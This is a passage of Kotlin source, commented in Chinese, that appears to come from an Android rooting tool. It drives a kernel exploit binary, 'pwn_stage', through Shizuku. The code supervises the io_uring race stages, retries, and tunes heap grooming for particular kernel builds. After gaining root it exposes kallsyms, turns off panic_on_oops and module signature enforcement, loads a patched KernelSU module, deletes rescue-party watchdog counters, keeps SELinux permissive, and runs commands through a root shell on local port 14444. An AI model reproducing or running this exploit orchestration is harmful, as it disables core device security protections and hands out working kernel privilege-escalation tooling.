            // 空转到 deadline（实测空转 2分39秒无任何诊断）。用独立标志，空读不清除已开始状态。
            var hasProgress = false
            // 【2026-12-20】attempt 号回绕检测：全量扫描表里 attempt 从大变小（如 103→1）
            // 说明扫描表跑完一轮。旧版把它当"进度变化"重置计时，继续空转第二轮第三轮；
            // 实测第一轮 attempt 101/102/103 每个卡 25 秒刷 8 次，回绕后又卡 1/2/3，
            // 4 分钟全耗在这上面。这里记录上一次 attempt 号，回绕时给出提示但不重启
            // （第二轮仍可能命中），主要用于日志可读性与停滞判断的重置。
            var lastAttempt = -1
            fun attemptOf(line: String): Int {
                val m = Regex("attempt=(\\d+)").find(line) ?: return -1
                return m.groupValues[1].toIntOrNull() ?: -1
            }
            // 【2026-12-20】竞态命中后 Stage A 二次采样偶发读到 0x42 poison 会触发
            // QUARANTINE "stage A leak invalid"。这说明竞态参数正确、只是采样时序偶发
            // 不对，有限次自动重启重试比直接判失败更有效（MAA 18:34 日志实证：
            // RACEPOST root=1 + STEP_ROOT stage=1 已命中，却因二次采样终止）。
            var quarantineRetries = 0
            // 【2026-12-21 PGT-AN10】Stage A 跑通后会进入第二个 attempt 准备 Stage B，
            // 这段准备过程没有任何进度行（pwn_stage 的 make_window_holder / aux 线程
            // 都不打印），旧看门狗按普通 20s 停滞直接 kill，把已拿到的 cred/slide 一起
            // 丢了。这里单独记住 Stage A 已就绪，放宽阈值并扩大进度行匹配范围。
            var stageAReady = false
            var stageAReadyAt = 0L
            while (System.currentTimeMillis() < deadline) {
                val terminal = execSafe(
                    "grep -aE 'PWN_SUCCESS|PWN_FAILED|STEP_ALL_FAILED|QUARANTINE|STAGEA_INVALID' $DEV/pwn_auto.log | tail -1"
                ).trim()
                if (terminal.contains("PWN_SUCCESS")) {
                    onProgress("提权成功 PWN_SUCCESS")
                    return true
                }
                if (terminal.isNotEmpty()) {
                    // 【2026-12-20】竞态已命中（STEP_ROOT / root=1）但 Stage A 二次采样
                    // 偶发 poison 导致的 QUARANTINE，属可恢复的时序抖动，自动重启最多重试 2 次。
                    // 二次采样成功样本（MAA 18:24 delay=160 lead=5000）证明这条链能通。
                    val hitRaceButSampleFailed = terminal.contains("QUARANTINE") &&
                        terminal.contains("stage A leak invalid") &&
                        execSafe("grep -aE 'STEP_ROOT|root=1' $DEV/pwn_auto.log | head -1").trim().isNotEmpty()
                    val maxQuarantine = if (lgeKernel || alt839Kernel) 6 else 2
                    if (hitRaceButSampleFailed && quarantineRetries < maxQuarantine) {
                        quarantineRetries++
                        // 【2026-12-21 实测纠错】不要把 QUARANTINE 的“最后一次 STEP”当成成功点。
                        // MAG 17:15/19:19 与 ELI 10:21/11:30 的真实成功都来自全量扫描原表，
                        // 而 QUARANTINE 前一行常是半命中（pooo=1 rmem=1344），缩成单组合单 delay
                        // 只会反复半命中。这里改为重启完整全量扫描：成功组合仍前置，delay/端口映射不变，
                        // 多数成功点在 attempt=12/29/55/61，重启成本很低。
                        // 【2026-12-25 LGE】LGE 同样走全量扫描，仅在重试时轮换 prefill/groom 相位
                        // 规避 slab 相位不匹配导致的 'B' 哨兵，不再锁定单一 CPU 组合。
                        onProgress(
                            if (lgeKernel || alt839Kernel)
                                "竞态已命中但 Stage A 读回 'B' 哨兵，全量扫描并轮换 prefill/groom 相位重试 $quarantineRetries/$maxQuarantine…"
                            else
                                "竞态已命中但二次采样偶发失效，自动重启全量扫描重试 $quarantineRetries/$maxQuarantine…"
                        )
                        // 重试前把本次 Stage A 采样细节（STEPSCAN/STEPRING/STEPPIPE/STAGEA_INVALID）写进日志，
                        // 否则 STAGEA_INVALID 失败时日志里只有一行结果，看不到 recv/errno/slide 细节。
                        dumpDiagnostics(terminal)
                        killPwn()
                        // QUARANTINE 后 payload 为保住危险 fd 会忽略 SIGTERM 并 pause()，
                        // pkill 杀不掉；若再启动第二个 pwn_stage 会叠出 2500+ io_uring 环
                        // 与悬挂描述符双份占用，是 X60 GT 11:03 异常中断的诱因。
                        // X60 GT 检测到隔离进程仍在则直接收口，要求完整重启清内核态。
                        if (agi240Kernel &&
                            execSafe("pgrep -x pwn_stage | head -1").trim().isNotEmpty()
                        ) {
                            onProgress("Stage A 已命中但二次采样失效，危险描述符已隔离；请完整重启后重试")
                            dumpDiagnostics(terminal)
                            if (fatalOnMiss) throw IllegalStateException(
                                "Stage A 已命中但二次采样失效（危险描述符已隔离），请完整重启后重试"
                            )
                            return false
                        }
                        // 多等一点让上一轮 2500+ io_uring 环释放的 slab 页真正归还 buddy
                        Thread.sleep(if (lgeKernel || alt839Kernel) 1500 else 500)
                        startStage(
                            when {
                                lgeKernel -> lgeScanEnv(quarantineRetries)
                                alt839Kernel -> altScanEnv(quarantineRetries)
                                agi240Kernel -> agi240ScanEnv(quarantineRetries)
                                else -> env
                            }
                        )
                        stageAReady = false
                        stageAReadyAt = 0L
                        lastProgress = ""
                        hasProgress = false
                        lastAttempt = -1
                        lastChange = System.currentTimeMillis()
                        // 新进程重新给足完整 timeoutMs 预算，避免重试次数一多撞旧总 deadline。
                        deadline = lastChange + timeoutMs
                        continue
                    }
                    killPwn()
                    onProgress("本轮终止：$terminal")
                    dumpDiagnostics(terminal)
                    if (fatalOnMiss) throw IllegalStateException(terminal)
                    return false
                }
                val stageAMark = execSafe("grep -aE 'STAGEA_READY' $DEV/pwn_auto.log | tail -1").trim()
                if (stageAMark.isNotEmpty() && !stageAReady) {
                    stageAReady = true
                    stageAReadyAt = System.currentTimeMillis()
                    // Stage A 一旦就绪，把总 deadline 顺延到覆盖完整 Stage B 独立预算：
                    // X60 GT 实测 Stage A 3m21s 才命中，旧逻辑 Stage B 只跑了 40s 就被
                    // 4 分钟总超时杀掉（尽管独立预算是 180s）。
                    deadline = maxOf(deadline, stageAReadyAt + stageBBudgetMs + 15_000L)
                    onProgress("Stage A 已完成（root=1，cred/sqes/slide 已拿到），等待 Stage B 二次竞态…")
                    lastChange = stageAReadyAt
                }
                // 【2026-12-25】按 boot_id 统计 121 份日志：Stage A 成功后同 boot 内 0 例翻盘，
                // 全部成功案例的 Stage A→PWN 最长 3m02s（多数 3~30s）。
                // 因此 Stage A 就绪后给 Stage B 单独 180s 预算，无终态标记也直接中止，
                // 不再空耗到 4/8 分钟总超时；QUARANTINE/PWN_FAILED/STAGEA_INVALID 则更早立即终止。
                if (stageAReady && stageAReadyAt > 0L &&
                    System.currentTimeMillis() - stageAReadyAt > stageBBudgetMs
                ) {
                    killPwn()
                    onProgress("二次竞态失效：Stage A 已就绪但 Stage B 超过 ${stageBBudgetMs / 60_000} 分钟未命中")
                    dumpDiagnostics("STAGEB_TIMEOUT")
                    throw IllegalStateException(
                        "二次竞态失效（Stage A 已就绪但 Stage B 超过 ${stageBBudgetMs / 60_000} 分钟未命中），请完整重启后重试"
                    )
                }
                val latest = execSafe(
                    "grep -aE 'STEP SCAN|STAGEA_OPTS|STEP attempt|STEP_ROOT|STAGEA|STEPB|STEPCAPS' $DEV/pwn_auto.log | tail -1"
                ).trim()
                // 【2026-12-22】latest 为空（grep 偶发读不到日志 / Shizuku 远程进程高负载失败）
                // 时绝不能覆盖 lastProgress 或重置 lastChange：否则停滞守卫被绕过，看门狗失效。
                // 保留上一次有效进度行，让停滞计时继续走，超时后正常 kill + 抓 wchan 诊断。
                if (latest.isNotEmpty() && latest != lastProgress) {
                    val a = attemptOf(latest)
                    if (a > 0 && lastAttempt > 0 && a < lastAttempt) {
                        // attempt 号回绕（如 103→1）：payload 每组 CPU 组合内部 attempt 从 0 重新编号，
                        // 说明切换到下一组 CPU 组合（不是整个 32 组合扫描表跑完）。
                        onProgress("切换下一组 CPU 组合（attempt $lastAttempt→$a）…")
                    }
                    if (a > 0) lastAttempt = a
                    lastProgress = latest
                    hasProgress = true
                    lastChange = System.currentTimeMillis()
                }
                // Stage A 已就绪时放宽到 60 秒：这段在准备 Stage B 的 holder / aux，
                // 不打印进度行，20 秒误杀会丢掉整条链最难的成果。
                val effectiveStallMs = if (stageAReady) 60_000L else stallLimitMs
                // 停滞条件二选一：
                // (a) 曾读到进度，但 latest 长时间不变（含 latest 空读→计时继续，不再被绕过）；
                // (b) 始终没读到任何进度行（grep 持续失败），启动 30s 后也要诊断终止，
                //     避免 hasProgress=false 时看门狗同样失效、空转到 deadline。
                val stalled = (hasProgress && System.currentTimeMillis() - lastChange > effectiveStallMs) ||
                        (!hasProgress && System.currentTimeMillis() - stageStart > 30_000L)
                if (stalled) {
                    killPwn()
                    val tail = execSafe("tail -n 30 $DEV/pwn_auto.log 2>/dev/null").trim()
                    // 抓线程等待点：不需要重编 payload 就能定位卡在 accept / futex / race 的哪一步。
                    val wchan = execSafe(
                        "P=${'$'}(pgrep -x pwn_stage | head -1); " +
                            "[ -z \"${'$'}P\" ] && echo NO_PWN || " +
                            "(echo pid=${'$'}P; cat /proc/${'$'}P/wchan 2>/dev/null; echo; " +
                            "for t in /proc/${'$'}P/task/*/wchan; do echo -n \"${'$'}t=\"; " +
                            "cat ${'$'}t 2>/dev/null; echo; done)"
                    ).trim()
                    onProgress("进度停滞诊断:\n$tail\n--- 线程等待点 ---\n$wchan")
                    throw IllegalStateException(
                        (if (stageAReady)
                            "已进入 Stage A（root=1，cred/sqes/slide 已拿到）但 Stage B 未推进"
                        else if (!hasProgress)
                            "启动 30 秒仍未读到任何进度行（日志读取失败或 pwn_stage 未产出）"
                        else "提权进度停滞超过 ${effectiveStallMs / 1000} 秒") +
                            "（停在 ${lastProgress.ifEmpty { "<无进度行>" }}），已终止，避免卡死导致重启" +
                        if (tail.isNotEmpty()) "\n--- pwn_auto.log 尾部 ---\n$tail" else ""
                    )
                }
                onProgress(latest.ifEmpty { "提权进行中…" })
                Thread.sleep(3000)
            }
            killPwn()
            if (fatalOnMiss) {
                // 超时也抓一份门限统计与 Stage A 采样，否则日志只剩超时一行无从调参
                dumpDiagnostics("STEP_ALL_FAILED")
                throw IllegalStateException("提权超时（${timeoutMs / 60_000} 分钟），建议重启后重试")
            }
            return false
        }

        // 【2026-12-22/23/24 三簇平台：AMM-AN00 gef70c8a / DVD-AN80 gfdd1bcc / LGE-AN00 g49e82b2】
        // 都是 1+3+4 三簇，Stage A cross-cache 窗口偏窄、
        // 竞态命中后读回 aux 的 'B' 哨兵（0x42424242…，STAGEA_INVALID cred=0 slide=0）。
        // 对这几款内核加大预填密度(2048→2560)与 slab 稳定等待(20→40ms)，其余机型保持默认零回归；
        // 用户可通过 /data/local/tmp/pwn_opts 覆盖做 A/B。
        // LGE-AN00 的 pwn_stage_510 已移植 Stage A 旋钮，g49e82b2e0691 走这条调参。
        val slowSoc = deviceInfo().kernel.contains("gfdd1bccc32be") ||
            deviceInfo().kernel.contains("gef70c8ac1ab0") ||
            deviceInfo().kernel.contains("g49e82b2e0691")
        val gfddTune = if (slowSoc)
            " REBIRTH_PREFILL_PLAIN=2560 REBIRTH_GROOM_WAIT_MS=40" else ""
        // 【2026-12-25 按 121 份日志统一统计】40 份完整成功中最慢 4m05s（AMM 12-21，
        // Stage A 1m03s + Stage B 3m02s），中位 54s；8 分钟档历史上 3 次全部超时失败。
        // 故放宽档从 8 分钟缩到 5 分钟（覆盖 40/40 全部成功），常规档保持 4 分钟；
        // 再叠加 Stage A 就绪后 Stage B 180s 独立预算（见 runStage），二次偶发失效直接中止，
        // 不再空耗到总超时。终态标记 QUARANTINE / PWN_FAILED / STEP_ALL_FAILED / STAGEA_INVALID
        // 已走立即 killPwn()，'0x4242...' 全 'B' 哨兵不再拖成 4/8 分钟超时。
        val extraTimeout = slowSoc || deviceInfo().kernel.contains("gd1cdcc28f0f7") ||
            alt839Kernel || agi240Kernel
        val exploitTimeoutMs = if (extraTimeout) 5 * 60 * 1000L else 4 * 60 * 1000L
        when {
            lgeKernel -> runStage(
                lgeScanEnv(0),
                "启动 pwn_stage（LGE 全量扫描：成功组合 {2,3,6,4}/{0,5,6,4} 已前置 + prefill=2560/groom=40ms）…",
                exploitTimeoutMs, 20_000L, fatalOnMiss = true
            )
            alt839Kernel -> runStage(
                altScanEnv(0),
                "启动 pwn_stage（60 Plus 全量扫描 + Stage A 多批泄漏重喷/prefill 相位轮换）…",
                exploitTimeoutMs, 25_000L, fatalOnMiss = true, stageBBudgetMs = 180_000L
            )
            agi240Kernel -> runStage(
                agi240ScanEnv(0),
                "启动 pwn_stage（X60 GT 全量扫描 + Stage B 表头重扫/独立 4 分钟预算）…",
                exploitTimeoutMs, 25_000L, fatalOnMiss = true, stageBBudgetMs = 240_000L
            )
            else -> runStage(
                "env REBIRTH_SCAN=1 REBIRTH_TIMING=1$gfddTune ",
                "启动 pwn_stage（自动适配 CPU 组合，成功组合已前置）…",
                exploitTimeoutMs, 20_000L, fatalOnMiss = true
            )
        }
    }

    /**
     * 删除 rescue-party 的看门狗计数，成功返回 WATCHDOG_CLEARED。
     * 优先走 14444 root socket，失败再退回 su；删不掉就抛固定文案，
     * UI 据此弹 Root 授权引导，并且不会继续软重启 / 修复 LSP。
     */
    fun clearWatchdog(): Result<String> = runCatching {
        val script = """
            rm -f $WATCHDOG_MITIGATION 2>/dev/null
            if [ -e $WATCHDOG_MITIGATION ]; then
                echo "WATCHDOG_STILL_EXISTS"
            else
                echo "WATCHDOG_CLEARED"
            fi
        """.trimIndent()
        val primary = runCatching { rootExec(script, 10_000) }.getOrNull()
        val primaryOut = primary?.let { (it.stdout + "\n" + it.stderr).trim() }.orEmpty()
        if (primaryOut.contains("WATCHDOG_CLEARED")) return@runCatching primaryOut
        val viaSu = runCatching { execSu(script, 10_000) }.getOrNull()
        val suOut = viaSu?.let { (it.stdout + "\n" + it.stderr).trim() }.orEmpty()
        val combined = listOf(primaryOut, suOut).filter { it.isNotBlank() }.joinToString("\n")
        if (combined.contains("WATCHDOG_CLEARED")) return@runCatching combined
        throw IllegalStateException(WATCHDOG_NEED_ROOT)
    }

    /**
     * 临时 Root 成功后的收尾：删除 /metadata/watchdog/mitigation_count.txt，
     * 避免 rescue-party 计数让后续软重启变成完整重启（临时 Root 丢失），
     * 并自动校准 SELinux 保持 Permissive（对齐 TimerRoot，保障网络可用）。
     * 收尾失败不影响 Root 成功，调用方只需把输出写进日志。
     */
    fun postRootCleanup(): Result<String> = clearWatchdog().also {
        ensureNetworkPermissive()
    }

    /** root 下 dump 本次 kallsyms，并回传内容给 App（用于 host 侧或打包的 ko_patch） */
    fun dumpKallsyms(): Result<String> = runCatching {
        val rc = rootExec("echo 0 > /proc/sys/kernel/kptr_restrict; cat /proc/kallsyms > $KS; chmod 666 $KS")
        if (rc.exitCode != 0) throw IllegalStateException("dump kallsyms failed")
        execSafe("wc -l $KS")
    }

    /**
     * 读取上次开机的内核崩溃现场（pstore/ramoops 或 last_kmsg）。
     * 【2026-12-23】6/7 加载 ko 若触发内核 panic 会整机重启，重启后 dmesg 已清空；
     * ramoops 里的 console-ramoops 保留上一次 panic/oops 的关键行，提权成功后可读。
     */
    fun dumpLastCrash(): String {
        val cmd = "for f in /sys/fs/pstore/console-ramoops* /sys/fs/pstore/dmesg-ramoops* /proc/last_kmsg; do " +
            "[ -r \"\$f\" ] && { echo \"=== \$f ===\"; grep -iE 'panic|Oops|BUG|kernelsu|Unable to handle|pc :|Call trace|Internal error' \"\$f\" | tail -40; }; done 2>/dev/null"
        return rootExec(cmd).stdout.trim()
    }

    /**
     * 调用 ko_patch（在 root shell 里执行，需要读写 ko 文件）。
     * uapi 取当前已安装管理器的 UAPI 版本（4/5/6/7），让 ko 的 get_info 上报值和管理器一致，
     * 避免 3.3.2 报“请更新内核”、3.3.1 报“需要更新管理器”这类 UAPI 不匹配。
     */
    fun patchKo(uapi: Int = 6): Result<String> = runCatching {
        val vermagic = deviceInfo().koVermagic
        val koSrc = "$DEV/${deviceInfo().koAsset}"
        val cmd = "$KO_PATCH $koSrc $KSU_FINAL $KS '$vermagic' $uapi"
        val r = rootExec(cmd)
        if (r.exitCode != 0) throw IllegalStateException("ko_patch failed: ${r.stderr}")
        // ko_patch 的诊断写到 stderr，rootExec 按 io_uring socket 回传时可能并入 stdout，也可能留在 stderr。
        // 两边都带上，日志才能看到 uapi_patched=1 的实际结果。
        listOf(r.stdout, r.stderr).filter { it.isNotBlank() }.joinToString("\n")
    }

    /**
     * 加载 ko：关 panic、后台 insmod，并轮询确认模块进入 Live（而非卡在 Loading）。
     * 【坑 2026-12-23】AMM-AN00 实机出现 insmod 后 /proc/modules 停在 `Loading (OE+)`、
     * ko 未 Live → ksud 未完成安装、管理器显示「未安装」、su 全程 inaccessible。
     * 故这里最多轮询 12 秒等 Live；超时仍非 Live 时自动 dump insmod.out 与 dmesg 到日志，
     * 便于定位是 ksud 路径还是内核态残留问题。非 Live 不抛异常（提权已成功，避免误锁
     * flow_failed），但日志会明确标出 KO_NOT_LIVE 与诊断内容。
     */
    fun loadKo(): Result<String> = runCatching {
        val cmd = """
            echo 0 > /proc/sys/kernel/panic_on_oops 2>/dev/null
            echo 0 > /proc/sys/kernel/hung_task_panic 2>/dev/null
            echo 0 > /sys/module/module/parameters/sig_enforce 2>/dev/null
            dmesg -c >/dev/null 2>&1
            INSMOD=/system/bin/insmod
            [ -x "${'$'}INSMOD" ] || INSMOD=insmod
            (setsid "${'$'}INSMOD" $KSU_FINAL > $DEV/insmod.out 2>&1 &)
        """.trimIndent()
        val r = rootExec(cmd, 20_000)
        // 【2026-12-26 X60 GT 13:27】insmod 后 pwn_stage 的 14444 root shell 可能失去响应
        // （nc 每次 60s 超时 exit=-1），但 KernelSU 模块已 Live、su 本地可用，设备实际已 Root。
        // 故模块与 su 验证一律走本地 shizuku shell，不依赖 14444；没拿到 su uid=0 才算失败。
        var mod = ""
        var suOut = ""
        for (i in 0 until 20) {
            Thread.sleep(1000)
            mod = execSafe("grep -i kernelsu /proc/modules 2>/dev/null", 5_000).trim()
            if (mod.contains("kernelsu") && mod.contains("Live")) {
                suOut = execSafe("su -c id 2>&1", 8_000).trim()
                if (suOut.contains("uid=0")) break
            }
        }
        val suOk = suOut.contains("uid=0")
        if (!mod.contains("kernelsu") && !suOk) {
            // 旧代码这里只抛 r.stderr（后台启动命令的 stderr 恒为空），导致日志只剩
            // 「insmod 失败: 」毫无线索。必须把 insmod 自身输出和 dmesg 拒载原因带回来。
            val insmodOut = localOrRoot("cat $DEV/insmod.out 2>/dev/null")
            val dmesg = localOrRoot(
                "dmesg 2>/dev/null | grep -iE 'kernelsu|ksu|insmod|Unknown symbol|version|relocation|CFI|Oops|BUG|Unable to handle' | tail -30"
            )
            val detail = buildString {
                if (insmodOut.isNotBlank()) append(" INSMOD_OUT: ").append(insmodOut)
                if (dmesg.isNotBlank()) append(" DMESG: ").append(dmesg)
                if (isBlank()) append(' ').append((r.stderr + " " + r.stdout).trim().ifBlank { "模块未出现在 /proc/modules" })
            }
            throw IllegalStateException("insmod 失败:$detail")
        }
        if (!suOk && !mod.contains("Live")) {
            val insmodOut = localOrRoot("cat $DEV/insmod.out 2>/dev/null")
            val dmesg = localOrRoot("dmesg 2>/dev/null | grep -iE \"kernelsu|ksu|insmod\" | tail -30")
            return@runCatching buildString {
                append(mod).append('\n').append("KO_NOT_LIVE (模块停在 Loading，请完整重启后重试或附此诊断)")
                if (insmodOut.isNotBlank()) append('\n').append("INSMOD_OUT: ").append(insmodOut)
                if (dmesg.isNotBlank()) append('\n').append("DMESG: ").append(dmesg)
            }.trim()
        }
        return@runCatching buildString {
            append(mod.ifBlank { "kernelsu (仅 su 通道可见)" })
            if (suOut.isNotBlank()) append('\n').append("Verify: ").append(suOut)
            if (!mod.contains("Live")) append('\n').append("KO_PROC_NOT_LIVE_BUT_SU_OK (14444 通道可能已卡死，Root 已生效)")
        }.trim()
    }

    /** 诊断命令优先本地 shizuku shell，读不到再退回 14444（insmod 后 14444 可能卡死）。 */
    private fun localOrRoot(cmd: String): String {
        val local = execSafe(cmd, 8_000).trim()
        if (local.isNotBlank()) return local
        return runCatching { rootExec(cmd, 8_000).stdout.trim() }.getOrDefault("")
    }

    /** 通过 14444 root shell 执行（提权成功后监听） */
    private fun rootExec(cmd: String, timeoutMs: Int = 60_000): ExecResult {
        val script = "printf '%s\\n' '${cmd.replace("'", "'\\''")}' | nc 127.0.0.1 14444"
        return exec(script, timeoutMs)
    }

    /**
     * Shizuku 13.x 把 newProcess 改为 private（16KB 页面安全加固），用反射调用。
     * 该方法在 Shizuku 进程内 fork shell（uid 2000），正是本提权链需要的上下文。
     */
    private fun shizukuNewProcess(cmd: Array<String>): Process {
        val m = Shizuku::class.java.getDeclaredMethod(
            "newProcess",
            Array<String>::class.java, Array<String>::class.java, String::class.java
        )
        m.isAccessible = true
        return m.invoke(null, cmd, null, null) as Process
    }

    /** 通过 Shizuku 执行命令（uid 2000），带超时 */
    private fun exec(cmd: String, timeoutMs: Int = 30_000, log: Boolean = true): ExecResult {
        val p: Process = shizukuNewProcess(arrayOf("sh", "-c", cmd))
        val stdout = StringBuilder(); val stderr = StringBuilder()
        val t1 = Thread { BufferedReader(InputStreamReader(p.inputStream)).forEachLine { stdout.appendLine(it) } }
        val t2 = Thread { BufferedReader(InputStreamReader(p.errorStream)).forEachLine { stderr.appendLine(it) } }
        t1.isDaemon = true; t2.isDaemon = true
        t1.start(); t2.start()
        // Shizuku 的远程 Process 不支持 waitFor(timeout, unit)，会抛 "process hasn't exited"；
        // 且主线程直接 waitFor() 在 framework/zygote 重启窗口可能永久阻塞（2026-12-23 LSP 修复卡死根因）。
        // 用守护线程等待 + 主线程 join 带上限，超时强杀并返回，保证任何命令都有确定上界。
        var code = -1
        val waiter = Thread {
            try { code = p.waitFor() } catch (_: Throwable) {}
        }
        waiter.isDaemon = true
        waiter.start()
        waiter.join(timeoutMs.toLong())
        if (waiter.isAlive) {
            try { p.destroyForcibly() } catch (_: Throwable) {}
            waiter.join(1000)
        }
        t1.join(1000); t2.join(1000)
        val result = ExecResult(code, stdout.toString(), stderr.toString())
        if (log) logExec(cmd, result, "shizuku")
        return result
    }

    /** 高频轮询专用：不写命令日志，避免 waitForIdle/runExploit 刷屏 */
    private fun execSafe(cmd: String, timeoutMs: Int = 30_000): String =
        try { exec(cmd, timeoutMs, log = false).stdout } catch (e: Throwable) { "" }

    /**
     * 启动自检 + 详细设备信息采集。走 shell（Shizuku）只读命令，不依赖 root，
     * 便于在竞态失败后从日志直接判断卡在门1（socket/网络栈）还是门2（CPU/时序）。
     * 返回多行文本，每行以 "DIAG " 开头，方便 grep。
     */
    fun dumpBootDiagnostics(): String {
        val lines = ArrayList<String>()
        fun add(tag: String, cmd: String) {
            val v = execSafe(cmd).trim().replace('\n', ' ')
            lines.add("DIAG $tag=${v.ifEmpty { "<empty>" }}")
        }
        // ---- 身份 / 芯片 ----
        add("model", "getprop ro.product.model; getprop ro.product.board")
        add("brand", "getprop ro.product.brand; getprop ro.product.manufacturer")
        add("soc_platform", "getprop ro.board.platform")
        add("soc_chipset", "getprop ro.hardware.chipset; getprop ro.chipname")
        add("android", "getprop ro.build.version.release; getprop ro.build.version.sdk")
        add("display_id", "getprop ro.build.display.id")
        add("boot_id", "cat /proc/sys/kernel/random/boot_id")
        add("kernel", "cat /proc/version")
        // ---- CPU 拓扑（关键：CPU 编号到物理核映射）----
        add("cpu_present", "cat /sys/devices/system/cpu/present 2>/dev/null")
        add("cpu_possible", "cat /sys/devices/system/cpu/possible 2>/dev/null")
        add("cpu_online", "cat /sys/devices/system/cpu/online 2>/dev/null")
        add("cpu_freqs", "for c in /sys/devices/system/cpu/cpu[0-9]*; do f=\$c/cpufreq/cpuinfo_max_freq; [ -r \$f ] && echo \"\$(basename \$c):\$(cat \$f)\"; done")
        add("cpu_clusters", "for c in /sys/devices/system/cpu/cpu[0-9]*; do p=\$c/topology/physical_package_id; [ -r \$p ] && echo \"\$(basename \$c):pkg\$(cat \$p)\"; done")
        add("cpu_capacity", "for c in /sys/devices/system/cpu/cpu[0-9]*; do p=\$c/cpu_capacity; [ -r \$p ] && echo \"\$(basename \$c):\$(cat \$p)\"; done")
        // ---- 内存 / 负载 ----
        add("meminfo", "grep -E 'MemTotal|MemAvailable|SwapTotal' /proc/meminfo")
        add("loadavg", "cat /proc/loadavg")
        add("uptime", "cat /proc/uptime")
        // ---- 门1：网络栈 / loopback / 端口（ve=99 诊断核心）----
        add("lo_addr", "ip -6 addr show lo 2>/dev/null | head -3")
        add("lo_route", "ip -6 route show table local 2>/dev/null | grep -E '::1|lo' | head -3")
        add("ipv6_enabled", "cat /proc/sys/net/ipv6/conf/all/disable_ipv6 2>/dev/null; cat /proc/sys/net/ipv6/conf/lo/disable_ipv6 2>/dev/null")
        add("port_range", "cat /proc/sys/net/ipv4/ip_local_port_range 2>/dev/null")
        add("tcp_mem", "cat /proc/sys/net/ipv4/tcp_mem 2>/dev/null")
        add("tcp_tw_reuse", "cat /proc/sys/net/ipv4/tcp_tw_reuse 2>/dev/null")
        // 直接测 ::1 回环 TCP 连接：toybox nc 支持 -6；连本机任意未监听端口会立即 refused，
        // 只要不是 EADDRNOTAVAIL 类错误就说明回环栈正常。nc 探测 1 端口看返回码区分。
        add("loopback_connect", "nc -6 -z -w 2 ::1 1 >/dev/null 2>&1; rc=\$?; if [ \$rc -eq 1 ]; then echo LOOPBACK_STACK_OK_REFUSED; elif [ \$rc -eq 0 ]; then echo LOOPBACK_PORT_OPEN; else echo \"LOOPBACK_FAIL_rc=\$rc\"; fi")
        add("race_port_probe", "for p in 20000 20001 24096; do nc -6 -z -w 1 ::1 \$p >/dev/null 2>&1; echo \"\$p:rc\$?\"; done")
        add("fd_limit", "ulimit -n")
        // ---- Root 通道 / 竞态残留 ----
        add("su_check", "command -v su 2>/dev/null || echo NO_SU")
        add("ksu_module", "grep -i kernelsu /proc/modules 2>/dev/null | head -2")
        add("pwn_residue", "pgrep -a pwn_stage 2>/dev/null | head -3 || echo NO_PWN")
        add("flags", "ls -l /data/local/tmp/SLIDE_FLAG /data/local/tmp/ROOTED_FLAG /data/local/tmp/pwn_auto.log 2>/dev/null")
        return lines.joinToString("\n")
    }

    data class ExecResult(val exitCode: Int, val stdout: String, val stderr: String)
}
